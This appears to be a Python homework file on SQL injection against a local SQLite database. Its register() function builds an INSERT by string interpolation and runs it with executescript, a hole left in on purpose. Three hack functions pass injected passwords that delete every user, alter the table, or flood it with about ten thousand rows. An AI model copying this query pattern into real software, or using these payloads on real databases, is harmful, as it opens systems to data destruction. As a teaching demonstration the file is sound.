import sqlite3


def register(username: str, password: str) -> None:
    with sqlite3.connect('../homework.db') as conn:
        cursor = conn.cursor()
        cursor.executescript(
            f"""
            INSERT INTO `table_users` (username, password)
            VALUES ('{username}', '{password}')  
            """
        )
        conn.commit()


def hack1() -> None:
    username: str = ">:3"
    password: str = ">:3'); DELETE FROM table_users --"
    register(username, password)

def hack2() -> None:
    username: str = ">:3"
    password: str = ">:3'); ALTER TABLE table_users ADD COLUMN '>:3' TEXT; --"
    register(username, password)

def hack3() -> None:
    username: str = ">:3"
    password: str = (
        ">:3'); "
        "INSERT INTO table_users (username, password) VALUES "
        + ", ".join([f"('>:3', '>:3')" for i in range(1, 10100)])
        + "; --"
    )
    register(username, password)


if __name__ == '__main__':
    register('wignorbo', 'sjkadnkjasdnui31jkdwq')
    hack3()
